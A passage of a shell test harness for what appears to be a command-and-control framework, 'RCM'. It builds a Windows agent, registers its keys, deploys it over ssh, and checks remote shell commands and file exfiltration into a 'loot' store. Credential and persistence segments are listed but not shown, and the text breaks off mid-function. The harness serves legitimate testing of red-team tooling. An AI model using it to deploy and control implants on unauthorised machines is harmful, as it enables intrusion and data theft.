#!/bin/sh
# tools/windows_functional_tests.sh - dedicated, segmented Windows
# functional test suite for RCM.
#
# BLUF: build (or reuse) a CONSOLE-subsystem Windows agent, register its
# build_keys row into the test C2 database, deploy it to a Windows test
# box over a HELD ssh session (a detached `start /b` launch never
# beacons on this box), wait for its os==windows session on the C2 API,
# then run the requested functional segments (core / fs / ext / media /
# cred / persist / net / pty / ads / soak) with real assertions, print a
# per-segment PASS/FAIL report plus a JSON summary, and clean up the
# agent, the held ssh and the remote temp dir via an EXIT trap.
#
# Each segment is independently runnable and skips cleanly: set
# WINFUNCS_SEGMENTS to a comma list of what to run and WINFUNCS_SKIP to
# a comma list of what to suppress. A missing environment (no box, no
# API key) prints "WINDOWS FUNCTIONAL SKIPPED: <reason>" and exits 0, so
# the suite is safe to wire into CI unconditionally. Once deployment has
# started, failures exit 1.
#
# Environment:
#   API_URL              C2 API base URL (default http://127.0.0.1:8081)
#   API_KEY              X-API-KEY for the C2 API (required)
#   WIN_HOST             Windows test box (required)
#   WIN_USER             ssh user on the box (required)
#   WIN_PASSWORD         ssh password (required; handed to ssh/scp via a
#                        temp SSH_ASKPASS helper, never on a command line)
#   TEST_C2_HOST         C2 host the agent calls home to (required when a
#                        fresh build is needed and for net checks)
#   TEST_C2_PORT         agent listener port (default 8443)
#   TEST_C2_TRANSPORT    agent transport (default tls)
#   WINFUNCS_SEGMENTS    comma list to run (default: all)
#   WINFUNCS_SKIP        comma list to suppress (default: empty)
#   WINFUNCS_SERVER_DB   C2 sqlite DB to register the build into
#                        (default /root/rcm-test/c2_audit.db)
#   WINFUNCS_SOURCE_DB   builder-side sqlite DB holding build_keys rows
#                        (default /root/rcm-dev/c2_audit.db)
#   WINFUNCS_AGENT_MAX_AGE  max age (seconds) for a dist/ exe to count
#                        as "fresh" (default 86400; else rebuild)
#   WINFUNCS_AGENT_MIN_AGE  min age (seconds): younger dist/ exes may
#                        still be mid-write by a concurrent build and
#                        are never picked (default 60)
#   WINFUNCS_SOAK_SECS   soak duration in seconds (default 600)
#   AGENT_KEEP           1 = leave the agent running and the remote dir
#                        in place for debugging (default 0)
#
# POSIX sh; no bashisms. Exit codes: 0 = all requested segments passed
# (or the suite skipped), 1 = at least one segment failed after deploy.

set -u

ALL_SEGMENTS="core fs ext media cred persist net pty ads soak"

say()  { printf '%s\n' "$*"; }
skip() { say "WINDOWS FUNCTIONAL SKIPPED: $*"; exit 0; }
fail() { say "WINDOWS FUNCTIONAL FAIL: $*"; exit 1; }

# --- Environment -------------------------------------------------------

API_URL="${API_URL:-http://127.0.0.1:8081}"
API_KEY="${API_KEY:-}"
TEST_C2_PORT="${TEST_C2_PORT:-8443}"
TEST_C2_TRANSPORT="${TEST_C2_TRANSPORT:-tls}"
WINFUNCS_SEGMENTS="${WINFUNCS_SEGMENTS:-core,fs,ext,media,cred,persist,net,pty,ads,soak}"
WINFUNCS_SKIP="${WINFUNCS_SKIP:-}"
AGENT_KEEP="${AGENT_KEEP:-0}"
WINFUNCS_SERVER_DB="${WINFUNCS_SERVER_DB:-/root/rcm-test/c2_audit.db}"
WINFUNCS_SOURCE_DB="${WINFUNCS_SOURCE_DB:-/root/rcm-dev/c2_audit.db}"
WINFUNCS_AGENT_MAX_AGE="${WINFUNCS_AGENT_MAX_AGE:-86400}"
WINFUNCS_AGENT_MIN_AGE="${WINFUNCS_AGENT_MIN_AGE:-60}"
WINFUNCS_SOAK_SECS="${WINFUNCS_SOAK_SECS:-600}"

SESSION_TIMEOUT=120     # wait for the agent check-in
CMD_TIMEOUT=60          # default command output budget
EXT_TIMEOUT=120         # extension job output budget
PTY_TIMEOUT=60          # pty marker budget
SHOT_TIMEOUT=120        # screenshot artifact budget
SOAK_STEP=20            # soak op cadence

[ -n "$API_KEY" ] || skip "API_KEY is not set"
[ -n "${WIN_HOST:-}" ]     || skip "WIN_HOST is not set"
[ -n "${WIN_USER:-}" ]     || skip "WIN_USER is not set"
[ -n "${WIN_PASSWORD:-}" ] || skip "WIN_PASSWORD is not set"

command -v ssh     >/dev/null 2>&1 || skip "ssh client not installed"
command -v scp     >/dev/null 2>&1 || skip "scp client not installed"
command -v curl    >/dev/null 2>&1 || skip "curl not installed"
command -v base64  >/dev/null 2>&1 || skip "base64 not installed"
command -v python3 >/dev/null 2>&1 || skip "python3 not installed (needed for JSON, sqlite and the PE subsystem patch)"

# --- SSH_ASKPASS helper (password never on a command line) -------------

ASKPASS_FILE=""
ASKPASS_FILE=$(mktemp /tmp/rcm-winfuncs-askpass.XXXXXX) || skip "mktemp failed"
chmod 700 "$ASKPASS_FILE"
ESCAPED_PW=$(printf '%s' "$WIN_PASSWORD" | sed "s/'/'\\\\''/g")
{
    printf '#!/bin/sh\n'
    printf "printf '%%s\\n' '%s'\n" "$ESCAPED_PW"
} > "$ASKPASS_FILE"
chmod 700 "$ASKPASS_FILE"

export SSH_ASKPASS="$ASKPASS_FILE"
export SSH_ASKPASS_REQUIRE=force
export DISPLAY="${DISPLAY:-:0}"

SSH_OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=10 -o LogLevel=ERROR"
SSH_TARGET="${WIN_USER}@${WIN_HOST}"

# run_ssh <remote command...> - execute on the Windows box.
run_ssh() {
    # Bounded: the test box sshd hangs mid-session sometimes; never block
    # the suite (and the Jenkins sh step) longer than SSH_CMD_TIMEOUT.
    if command -v setsid >/dev/null 2>&1; then
        # shellcheck disable=SC2086
        timeout "${SSH_CMD_TIMEOUT:-180}" setsid ssh $SSH_OPTS "$SSH_TARGET" "$@" </dev/null 2>/dev/null
    else
        # shellcheck disable=SC2086
        timeout "${SSH_CMD_TIMEOUT:-180}" ssh $SSH_OPTS "$SSH_TARGET" "$@" </dev/null 2>/dev/null
    fi
}

# run_scp <src> <dst> - copy to/from the Windows box.
run_scp() {
    # Bounded transfer: a hung scp must surface as failure, not a hang.
    if command -v setsid >/dev/null 2>&1; then
        # shellcheck disable=SC2086
        timeout "${SSH_CMD_TIMEOUT:-180}" setsid scp $SSH_OPTS "$@" </dev/null 2>/dev/null
    else
        # shellcheck disable=SC2086
        timeout "${SSH_CMD_TIMEOUT:-180}" scp $SSH_OPTS "$@" </dev/null 2>/dev/null
    fi
}

# --- Cleanup state + EXIT trap -----------------------------------------

REMOTE_DIR=""       # remote temp dir on the box
HELD_SSH_PID=""     # local background ssh holding the agent session
WORKDIR=""          # local scratch dir
SID=""              # C2 session id of our agent
AGENT_IMAGE="rcm-winfuncs-agent.exe"

cleanup() {
    # Drop the held session FIRST so remote cleanup never races a still
    # running foreground agent on the channel.
    if [ -n "$HELD_SSH_PID" ]; then
        if [ "$AGENT_KEEP" = "1" ]; then
            say "[winfuncs] AGENT_KEEP=1: held ssh (pid $HELD_SSH_PID) left running"
        else
            kill "$HELD_SSH_PID" 2>/dev/null
            wait "$HELD_SSH_PID" 2>/dev/null
        fi
    fi
    # Remote cleanup still needs the askpass helper; taskkill covers the
    # case where the agent outlives the dropped session.
    if [ -n "$REMOTE_DIR" ]; then
        if [ "$AGENT_KEEP" = "1" ]; then
            say "[winfuncs] AGENT_KEEP=1: agent and $REMOTE_DIR left on the box"
        else
            run_ssh "taskkill /F /IM $AGENT_IMAGE >nul 2>&1" >/dev/null 2>&1
            run_ssh "rmdir /S /Q \"$REMOTE_DIR\" >nul 2>&1" >/dev/null 2>&1
        fi
    fi
    if [ -n "$WORKDIR" ]; then
        rm -rf "$WORKDIR"
    fi
    rm -f "$ASKPASS_FILE"
}
trap cleanup EXIT

# --- JSON helpers (python3; jq-free) ------------------------------------

# json_str <text> - print a JSON string literal for <text>.
json_str() {
    python3 -c 'import json,sys; sys.stdout.write(json.dumps(sys.argv[1]))' "$1"
}

# json_field <field> - extract a top-level string field from JSON stdin.
json_field() {
    python3 -c 'import json,sys
try:
    d = json.load(sys.stdin)
    v = d.get(sys.argv[1], "")
    sys.stdout.write(str(v) if not isinstance(v, (dict, list)) else json.dumps(v))
except Exception:
    pass' "$1"
}

# json_ids - extract top-level numeric "id" values from a JSON body.
json_ids() {
    printf '%s' "$1" | grep -oE '"id": ?[0-9]+' | grep -oE '[0-9]+'
}

# --- C2 API helpers -----------------------------------------------------

api_get() {
    curl -sf -m 20 -H "X-API-KEY: $API_KEY" "${API_URL}$1"
}
api_post() {
    curl -sf -m 60 -X POST -H "X-API-KEY: $API_KEY" \
        -H "Content-Type: application/json" -d "$2" "${API_URL}$1"
}
# api_post_file <path> <payload-file> - for very large JSON bodies.
api_post_file() {
    curl -sf -m 120 -X POST -H "X-API-KEY: $API_KEY" \
        -H "Content-Type: application/json" -d @"$2" "${API_URL}$1"
}
api_delete() {
    if [ $# -ge 2 ]; then
        curl -sf -m 20 -X DELETE -H "X-API-KEY: $API_KEY" \
            -H "Content-Type: application/json" -d "$2" "${API_URL}$1"
    else
        curl -sf -m 20 -X DELETE -H "X-API-KEY: $API_KEY" "${API_URL}$1"
    fi
}

# --- Command helpers (OUT / OUT_ERR / OUT_EXIT / REQ_ID are set here) ---

OUT=""; OUT_ERR=""; OUT_EXIT=""; REQ_ID=""

# send_cmd <command> - queue a command on our session; sets REQ_ID.
send_cmd() {
    RESP=$(api_post "/api/hosts/${SID}/command" "{\"command\":$(json_str "$1")}") || return 1
    REQ_ID=$(printf '%s' "$RESP" | grep -oE '"request_id": ?[0-9]+' | grep -oE '[0-9]+' | head -n 1)
    [ -n "$REQ_ID" ]
}

# poll_cmd <req_id> <timeout> - wait for output; sets OUT/OUT_ERR/OUT_EXIT.
poll_cmd() {
    _poll_id=$1; _poll_to=$2; _elapsed=0
    while [ "$_elapsed" -lt "$_poll_to" ]; do
        sleep 3; _elapsed=$((_elapsed + 3))
        RESP=$(api_get "/api/hosts/${SID}/output/${_poll_id}" 2>/dev/null) || continue
        case "$RESP" in
            *'"status":"completed"'*)
                OUT=$(printf '%s' "$RESP" | json_field output)
                OUT_ERR=$(printf '%s' "$RESP" | json_field error)
                OUT_EXIT=$(printf '%s' "$RESP" | json_field exit_code)
                return 0 ;;
        esac
    done
    return 1
}

# poll_ext <req_id> <timeout> - like poll_cmd but waits for the JOB_FINAL
# overwrite: ext:load first replies "Extension launched as Job N", then
# the completed job replaces that output under the same request id.
poll_ext() {
    _poll_id=$1; _poll_to=$2; _elapsed=0
    while [ "$_elapsed" -lt "$_poll_to" ]; do
        sleep 3; _elapsed=$((_elapsed + 3))
        RESP=$(api_get "/api/hosts/${SID}/output/${_poll_id}" 2>/dev/null) || continue
        case "$RESP" in
            *'"status":"completed"'*)
                OUT=$(printf '%s' "$RESP" | json_field output)
                OUT_ERR=$(printf '%s' "$RESP" | json_field error)
                OUT_EXIT=$(printf '%s' "$RESP" | json_field exit_code)
                case "$OUT" in
                    *"launched as Job"*) : ;;   # interim ack; keep polling
                    *) return 0 ;;
                esac ;;
        esac
    done
    return 1
}

# ext_run <name> <timeout> - deploy an extension via ext:load and wait
# for the final job output (sets OUT). Prints b64 source from the server.
ext_run() {
    SRC=$(api_get "/api/extensions/$1") || return 1
    B64=$(printf '%s' "$SRC" | json_field content | base64 | tr -d '\n')
    [ -n "$B64" ] || return 1
    send_cmd "ext:load $B64" || return 1
    poll_ext "$REQ_ID" "$2"
}

# agent_alive - is our session id still listed on the C2?
agent_alive() {
    H=$(api_get "/api/hosts") || return 1
    printf '%s' "$H" | python3 -c 'import sys,json
sid = int(sys.argv[1])
try:
    hosts = json.load(sys.stdin)
except Exception:
    sys.exit(1)
sys.exit(0 if any(h.get("id") == sid for h in hosts) else 1)' "$SID"
}

# host_field <field> - print one field of our session's host JSON.
host_field() {
    H=$(api_get "/api/hosts") || return 1
    printf '%s' "$H" | python3 -c 'import sys,json
sid = int(sys.argv[1]); fld = sys.argv[2]
try:
    hosts = json.load(sys.stdin)
except Exception:
    sys.exit(1)
for h in hosts:
    if h.get("id") == sid:
        sys.stdout.write(str(h.get(fld, ""))); sys.exit(0)
sys.exit(1)' "$SID" "$1"
}

# --- Check framework ----------------------------------------------------
# Every segment increments CHECKS / CHECKS_FAILED via check(); the wrapper
# prints "SEGMENT <name>: PASS|FAIL (<n> checks)" and records the result.

CHECKS=0
CHECKS_FAILED=0
RESULTS_FILE=""

# check <desc> <0=pass|1=fail> [detail]
check() {
    CHECKS=$((CHECKS + 1))
    if [ "$2" = "0" ]; then
        say "  [PASS] $1"
    else
        CHECKS_FAILED=$((CHECKS_FAILED + 1))
        say "  [FAIL] $1${3:+ - $3}"
    fi
}

# expect_cmd <desc> <command> <timeout> <expected-substring>
expect_cmd() {
    if send_cmd "$2" && poll_cmd "$REQ_ID" "$3"; then
        case "$OUT" in
            *"$4"*) check "$1" 0 ;;
            *) check "$1" 1 "output missing '$4'" ;;
        esac
    else
        check "$1" 1 "no completed output within ${3}s"
    fi
}

# --- Agent binary: reuse a fresh dist/ exe or build one ------------------

cd "$(dirname "$0")/.." || skip "cannot cd to repo root"

WORKDIR=$(mktemp -d /tmp/rcm-winfuncs.XXXXXX) || skip "mktemp -d failed"
RESULTS_FILE="$WORKDIR/results.tsv"
AGENT_WORK="$WORKDIR/$AGENT_IMAGE"

now_secs=$(date +%s)

# pick_agent - choose the newest dist/ exe whose mtime is at least
# WINFUNCS_AGENT_MIN_AGE seconds old (a younger file may still be
# mid-write by a concurrent build) and at most WINFUNCS_AGENT_MAX_AGE
# old. Prints the path; returns 1 when none qualifies.
pick_agent() {
    _now=$(date +%s)
    for f in $(ls -t dist/exe_windows_*.exe 2>/dev/null); do
        _m=$(stat -c %Y "$f" 2>/dev/null || echo 0)
        _age=$((_now - _m))
        if [ "$_age" -ge "$WINFUNCS_AGENT_MIN_AGE" ] \
            && [ "$_age" -lt "$WINFUNCS_AGENT_MAX_AGE" ]; then
            printf '%s\n' "$f"
            return 0
        fi
    done
    return 1
}

# build_agent - run the in-tree builder for our own console agent and
# set AGENT_BIN to the produced dist/ exe.
#
# Older builder binaries lack --console; the supported path then is to
# build without the flag and let prepare_agent patch the PE subsystem
# byte (the same emergency fallback tools/windows_smoke.sh uses).
build_agent() {
    [ -n "${TEST_C2_HOST:-}" ] || skip "no fresh dist/exe_windows_*.exe and TEST_C2_HOST not set for a build"
    say "[winfuncs] building windows agent (can take minutes)"
    # The builder invokes "cargo" from PATH; non-interactive ssh often
    # has a minimal PATH, so locate cargo and prepend its directory.
    CARGO_BIN=$(find_cargo 2>/dev/null) || CARGO_BIN=""
    if [ -n "$CARGO_BIN" ]; then
        PATH="$(dirname "$CARGO_BIN"):$PATH"
        export PATH
    fi
    CONSOLE_FLAG=""
    if [ ! -x ./target/release/builder ] && [ -n "$CARGO_BIN" ]; then
        say "[winfuncs] no prebuilt builder in this checkout - compiling (one-time, ~3-5 min)"
        if ! "$CARGO_BIN" build --release --bin builder > /tmp/winfuncs-builder.log 2>&1; then
            skip "builder compile failed - see /tmp/winfuncs-builder.log"
        fi
    fi
    if [ -x ./target/release/builder ]; then
        if ./target/release/builder --help 2>/dev/null | grep -q -- '--console'; then
            CONSOLE_FLAG="--console"
        else
            say "[winfuncs] target/release/builder lacks --console; will patch the PE subsystem byte instead"
        fi
        # shellcheck disable=SC2086
        ./target/release/builder --allow-vm $CONSOLE_FLAG --host "$TEST_C2_HOST" \
            --port "$TEST_C2_PORT" --transport "$TEST_C2_TRANSPORT" \
            --platform windows || return 1
    else
        [ -n "$CARGO_BIN" ] || skip "no builder binary and no cargo to build one"
        if "$CARGO_BIN" run --bin builder -- --help 2>/dev/null | grep -q -- '--console'; then
            CONSOLE_FLAG="--console"
        fi
        # shellcheck disable=SC2086
        "$CARGO_BIN" run --bin builder -- --allow-vm $CONSOLE_FLAG \
            --host "$TEST_C2_HOST" --port "$TEST_C2_PORT" \
            --transport "$TEST_C2_TRANSPORT" --platform windows || return 1
    fi
    AGENT_BIN=$(ls -t dist/exe_windows_*.exe 2>/dev/null | head -n 1)
    [ -n "$AGENT_BIN" ]
}

# find_cargo - locate a cargo binary: PATH first, then the usual
# rustup/user installs (non-interactive ssh often has a minimal PATH).
find_cargo() {
    if command -v cargo >/dev/null 2>&1; then
        printf 'cargo\n'
        return 0
    fi
    for c in /root/.cargo/bin/cargo /usr/local/cargo/bin/cargo \
        /var/lib/jenkins/.cargo/bin/cargo; do
        if [ -x "$c" ]; then
            printf '%s\n' "$c"
            return 0
        fi
    done
    for c in /root/.rustup/toolchains/*/bin/cargo; do
        if [ -x "$c" ]; then
            printf '%s\n' "$c"
            return 0
        fi
    done
    return 1
}

# pe_subsystem <file> - print the PE Subsystem WORD (2 = GUI, 3 = CUI).
pe_subsystem() {
    pe_off=$(od -An -tu4 -j 60 -N4 "$1" | tr -d ' ')
    od -An -tu2 -j $((pe_off + 92)) -N2 "$1" | tr -d ' '
}

# prepare_agent - copy AGENT_BIN to the scratch dir, ensure the console
# subsystem byte, and register its build_keys row into the test C2 DB.
#
# The agent hands its build_id to the server at check-in; the server can
# only complete the key exchange when build_keys has the row. dist file
# names carry the first 8 hex chars of the build uuid. When the source
# and server DB are the same file (symlink dev setup) this is a harmless
# no-op; when API_URL points at a separate server DB the INSERT OR
# REPLACE is what lets the agent register there.
prepare_agent() {
    say "[winfuncs] using agent binary: $AGENT_BIN"
    cp "$AGENT_BIN" "$AGENT_WORK" || fail "could not copy $AGENT_BIN to scratch dir"

    if [ "$(pe_subsystem "$AGENT_WORK")" != "3" ]; then
        say "[winfuncs] patching PE subsystem byte to CONSOLE (builder --console did not stick)"
        python3 - "$AGENT_WORK" <<'PYEOF' || fail "PE subsystem patch failed"
import sys

# PE layout: e_lfanew (u32 LE) at 0x3C; Subsystem (u16 LE) at
# e_lfanew + 0x5C; 3 = IMAGE_SUBSYSTEM_WINDOWS_CUI.
path = sys.argv[1]
with open(path, "r+b") as fh:
    fh.seek(0x3C)
    pe = int.from_bytes(fh.read(4), "little")
    fh.seek(pe + 0x5C)
    fh.write((3).to_bytes(2, "little"))
PYEOF
        [ "$(pe_subsystem "$AGENT_WORK")" = "3" ] || fail "PE subsystem patch did not stick"
    fi

    BUILD_HEX=$(printf '%s' "$AGENT_BIN" | sed -n 's/.*exe_windows_\([0-9a-f]\{8\}\)\.exe/\1/p')
    [ -n "$BUILD_HEX" ] || fail "cannot derive build id prefix from $AGENT_BIN"
    [ -f "$WINFUNCS_SOURCE_DB" ] || fail "source DB $WINFUNCS_SOURCE_DB missing (needed for build registration)"

    python3 - "$WINFUNCS_SOURCE_DB" "$WINFUNCS_SERVER_DB" "$BUILD_HEX" <<'PYEOF' || fail "build registration failed"
import sqlite3, sys

src_path, dst_path, prefix = sys.argv[1], sys.argv[2], sys.argv[3]
src = sqlite3.connect(src_path)
rows = src.execute(
    "SELECT build_id, private_key, profile, profile_data, challenge_key "
    "FROM build_keys WHERE build_id LIKE ?",
    (prefix + "%",),
).fetchall()
src.close()
if not rows:
    print("no build_keys row with prefix " + prefix + " in " + src_path)
    sys.exit(1)
if len(rows) > 1:
    print("ambiguous build_id prefix " + prefix)
    sys.exit(1)
dst = sqlite3.connect(dst_path)
dst.execute(
    "INSERT OR REPLACE INTO build_keys "
    "(build_id, private_key, profile, profile_data, challenge_key) "
    "VALUES (?, ?, ?, ?, ?)",
    rows[0],
)
dst.commit()
dst.close()
print("registered build " + rows[0][0])
PYEOF
}

# --- ssh reachability + API reachability ---------------------------------

say "[winfuncs] checking ssh access to $SSH_TARGET"
if ! run_ssh "echo RCM_SSH_OK" | tr -d '\r' | grep -q "RCM_SSH_OK"; then
    skip "ssh to $SSH_TARGET failed (check WIN_USER/WIN_PASSWORD)"
fi

HOSTS0=$(api_get "/api/hosts") || skip "C2 API not reachable at $API_URL"
BASE_IDS=$(json_ids "$HOSTS0")
say "[winfuncs] C2 API reachable at $API_URL"

WIN_TEMP=$(run_ssh "echo %TEMP%" | tr -d '\r' | tail -n 1)
case "$WIN_TEMP" in
    ""|"%TEMP%")
        fail "could not resolve %TEMP% on the box (is the ssh default shell cmd.exe?)" ;;
esac

# deploy_agent - copy the agent to a unique remote dir and launch it in a
# HELD ssh session.
#
# The agent runs in the FOREGROUND of a LIVE background ssh: the held
# connection is what keeps the agent's session alive on this box (a
# detached `cmd /c start /b` Session-0 launch never beacons). nohup +
# disown keep it off our job table; the EXIT trap still kills the PID.
deploy_agent() {
    REMOTE_DIR="${WIN_TEMP}\\rcm-winfuncs-$$-${ATTEMPT:-1}"
    REMOTE_DIR_FWD=$(printf '%s' "$REMOTE_DIR" | tr '\\' '/')
    run_ssh "mkdir \"$REMOTE_DIR\"" || fail "could not create remote temp dir $REMOTE_DIR"
    run_scp "$AGENT_WORK" "${SSH_TARGET}:${REMOTE_DIR_FWD}/${AGENT_IMAGE}" \
        || fail "scp of $AGENT_WORK to the box failed"
    say "[winfuncs] agent copied to $REMOTE_DIR"

    say "[winfuncs] launching agent in a held ssh session (foreground)"
    # shellcheck disable=SC2086
    nohup setsid ssh $SSH_OPTS -o ServerAliveInterval=15 -o ServerAliveCountMax=4 \
        "$SSH_TARGET" "\"${REMOTE_DIR}\\${AGENT_IMAGE}\"" \
        </dev/null >"$WORKDIR/agent_console.log" 2>&1 &
    HELD_SSH_PID=$!
    disown 2>/dev/null || :
    say "[winfuncs] agent launched (held ssh pid $HELD_SSH_PID)"
}

# reset_attempt - undo one deploy so a retry starts clean: drop the held
# ssh, taskkill the agent image and remove the remote dir.
reset_attempt() {
    kill "$HELD_SSH_PID" 2>/dev/null
    wait "$HELD_SSH_PID" 2>/dev/null
    HELD_SSH_PID=""
    run_ssh "taskkill /F /IM $AGENT_IMAGE >nul 2>&1" >/dev/null 2>&1
    run_ssh "rmdir /S /Q \"$REMOTE_DIR\" >nul 2>&1" >/dev/null 2>&1
    sleep 2
}

# wait_session - poll /api/hosts for a NEW os==windows session; sets SID.
wait_session() {
    elapsed=0
    while [ "$elapsed" -lt "$SESSION_TIMEOUT" ]; do
        sleep 5; elapsed=$((elapsed + 5))
        H=$(api_get "/api/hosts") || continue
        SID=$(printf '%s' "$H" | python3 -c 'import sys, json
base = set()
for tok in sys.argv[1].split():
    try: base.add(int(tok))
    except Exception: pass
try:
    hosts = json.load(sys.stdin)
except Exception:
    sys.exit(0)
for h in hosts:
    hid = h.get("id")
    if hid in base:
        continue
    if "windows" in str(h.get("os", "")).lower():
        print(hid)
        break' "$BASE_IDS" 2>/dev/null)
        [ -n "$SID" ] && break
    done
    [ -n "$SID" ]
}

# --- Attempt 1: fresh dist/ exe. Attempt 2: our own build -----------------

BUILT_OWN=0
ATTEMPT=1
AGENT_BIN=$(pick_agent) || AGENT_BIN=""
if [ -z "$AGENT_BIN" ]; then
    build_agent || skip "builder failed to produce a windows agent"
    BUILT_OWN=1
fi
prepare_agent
deploy_agent
if ! wait_session; then
    say "[winfuncs] last agent console output (if any):"
    tail -n 20 "$WORKDIR/agent_console.log" 2>/dev/null
    if [ "$BUILT_OWN" = "0" ]; then
        say "[winfuncs] reused exe did not check in; retrying with our own build"
        reset_attempt
        ATTEMPT=2
        if build_agent; then
            BUILT_OWN=1
            prepare_agent
            # The failed attempt may have left a registered session; take
            # a fresh baseline so the retry is detected as "new".
            HOSTS0=$(api_get "/api/hosts") || fail "C2 API went away"
            BASE_IDS=$(json_ids "$HOSTS0")
            deploy_agent
            if ! wait_session; then
                say "[winfuncs] last agent console output (if any):"
                tail -n 20 "$WORKDIR/agent_console.log" 2>/dev/null
                fail "no new os==windows session checked in within ${SESSION_TIMEOUT}s (own build)"
            fi
        else
            fail "reused exe did not check in and our own build failed"
        fi
    else
        fail "no new os==windows session checked in within ${SESSION_TIMEOUT}s"
    fi
fi
say "[winfuncs] new windows session: $SID"


# ========================================================================
# SEGMENTS
# ========================================================================

# --- core: shell sanity ---------------------------------------------------

seg_core() {
    if send_cmd "shell whoami" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        case "$OUT" in
            ?*) check "shell whoami returns output" 0 ;;
            *)  check "shell whoami returns output" 1 "empty output" ;;
        esac
    else
        check "shell whoami returns output" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    if send_cmd "shell exit 42" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        [ "$OUT_EXIT" = "42" ] \
            && check "exit code 42 propagates" 0 \
            || check "exit code 42 propagates" 1 "exit_code=$OUT_EXIT"
    else
        check "exit code 42 propagates" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    ERR_MARK="WINFUNCS_STDERR_$$"
    if send_cmd "shell cmd /c \"echo $ERR_MARK 1>&2\"" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        case "$OUT_ERR" in
            *"$ERR_MARK"*) check "stderr capture" 0 ;;
            *) check "stderr capture" 1 "stderr missing marker (err=$OUT_ERR)" ;;
        esac
    else
        check "stderr capture" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    if send_cmd "shell cmd /c \"for /l %i in (1,1,50) do @echo WINFUNCS_LINE_%i\"" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        LCOUNT=$(printf '%s' "$OUT" | grep -c "WINFUNCS_LINE_" 2>/dev/null)
        [ "$LCOUNT" = "50" ] \
            && check "50-line output intact" 0 \
            || check "50-line output intact" 1 "got $LCOUNT lines, want 50"
    else
        check "50-line output intact" 1 "no output within ${CMD_TIMEOUT}s"
    fi
}

# --- fs: listing, roundtrip, hashing, error path --------------------------

seg_fs() {
    expect_cmd "fs:ls C:\\ lists a root dir" "fs:ls C:\\" "$CMD_TIMEOUT" "Users"

    RT_CONTENT="WINFUNCS_ROUNDTRIP_$$"
    RT_B64=$(printf '%s' "$RT_CONTENT" | base64 | tr -d '\n')
    RT_PATH="${REMOTE_DIR}\\roundtrip.txt"
    if send_cmd "file:write|${REMOTE_DIR}|roundtrip.txt|${RT_B64}" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        [ "$OUT_EXIT" = "0" ] \
            && check "file:write succeeds" 0 \
            || check "file:write succeeds" 1 "exit=$OUT_EXIT err=$OUT_ERR"
    else
        check "file:write succeeds" 1 "no output within ${CMD_TIMEOUT}s"
    fi
    if send_cmd "file:read|${RT_PATH}" && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        # A successful file:read's whole response is one `file:data|...`
        # wire line: the server's downloads subsystem ingests the payload
        # and the request completes with EMPTY output. The content must be
        # verified via the session's loot ledger + download endpoint.
        _elapsed=0; LOOT_URL=""
        # The loot package is shared per COMPUTER, so scope the lookup to
        # THIS run's remote dir - stale roundtrip.txt files from earlier
        # runs must not be picked up.
        RD_MARK="rcm-winfuncs-$$-${ATTEMPT:-1}"
        while [ "$_elapsed" -lt "$CMD_TIMEOUT" ]; do
            LOOT=$(api_get "/api/sessions/${SID}/loot" 2>/dev/null) || LOOT=""
            if [ -n "$LOOT" ]; then
                LOOT_URL=$(printf '%s' "$LOOT" | python3 -c 'import sys, json
mark = sys.argv[1]
try:
    d = json.load(sys.stdin)
    root = d.get("root", "")
    for e in d.get("entries", []):
        p = e.get("path", "")
        if p.endswith("roundtrip.txt") and mark in p:
            print(root + "/" + p)
            break
except Exception:
    pass' "$RD_MARK" 2>/dev/null)
                [ -n "$LOOT_URL" ] && break
            fi
            sleep 3; _elapsed=$((_elapsed + 3))
        done
        if [ -n "$LOOT_URL" ]; then
            RT_DL=$(api_get "/api/downloads/${LOOT_URL}" 2>/dev/null) || RT_DL=""
            [ "$RT_DL" = "$RT_CONTENT" ] \
                && check "write+read roundtrip content matches" 0 \
                || check "write+read roundtrip content matches" 1 "download content mismatch"
        else
            check "write+read roundtrip content matches" 1 "roundtrip file not ingested into loot"
        fi
    else
        check "write+read roundtrip content matches" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    # 1 MB upload + agent-side sha256 cross-check. The base64 payload is
    # passed to python via a FILE (a 1.4 MB argv blows the exec limit).
    head -c 1048576 /dev/urandom > "$WORKDIR/big.bin"
    LOCAL_SHA=$(sha256sum "$WORKDIR/big.bin" | awk '{print $1}')
    base64 "$WORKDIR/big.bin" | tr -d '\n' > "$WORKDIR/big.b64"
    BIG_PATH="${REMOTE_DIR}\\big.bin"
    python3 - "$WORKDIR/big_payload.json" "$REMOTE_DIR" "$WORKDIR/big.b64" <<'PYEOF'
import json, sys
out, base_dir, b64_file = sys.argv[1], sys.argv[2], sys.argv[3]
with open(b64_file) as fh:
    b64 = fh.read().strip()
with open(out, "w") as fh:
    json.dump({"command": "file:write|" + base_dir + "|big.bin|" + b64}, fh)
PYEOF
    if send_cmd_file "$WORKDIR/big_payload.json" && poll_cmd "$REQ_ID" "$EXT_TIMEOUT"; then
        [ "$OUT_EXIT" = "0" ] \
            && check "1 MB file:write succeeds" 0 \
            || check "1 MB file:write succeeds" 1 "exit=$OUT_EXIT err=$OUT_ERR"
    else
        check "1 MB file:write succeeds" 1 "no output within ${EXT_TIMEOUT}s"
    fi
    if send_cmd "shell certutil -hashfile \"$BIG_PATH\" SHA256" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        NORMALIZED=$(printf '%s' "$OUT" | tr -d ' \r\n' | tr 'A-Z' 'a-z')
        case "$NORMALIZED" in
            *"$LOCAL_SHA"*) check "agent-side sha256 matches local" 0 ;;
            *) check "agent-side sha256 matches local" 1 "hash mismatch" ;;
        esac
    else
        check "agent-side sha256 matches local" 1 "no output within ${CMD_TIMEOUT}s"
    fi

    if send_cmd "file:read|${REMOTE_DIR}\\definitely_missing_$$.bin" \
        && poll_cmd "$REQ_ID" "$CMD_TIMEOUT"; then
        if [ -n "$OUT_ERR" ] && [ "$OUT_EXIT" != "0" ]; then
            check "file:read error path reports failure" 0
        else
            check "file:read error path reports failure" 1 "exit=$OUT_EXIT err empty"
        fi
    else
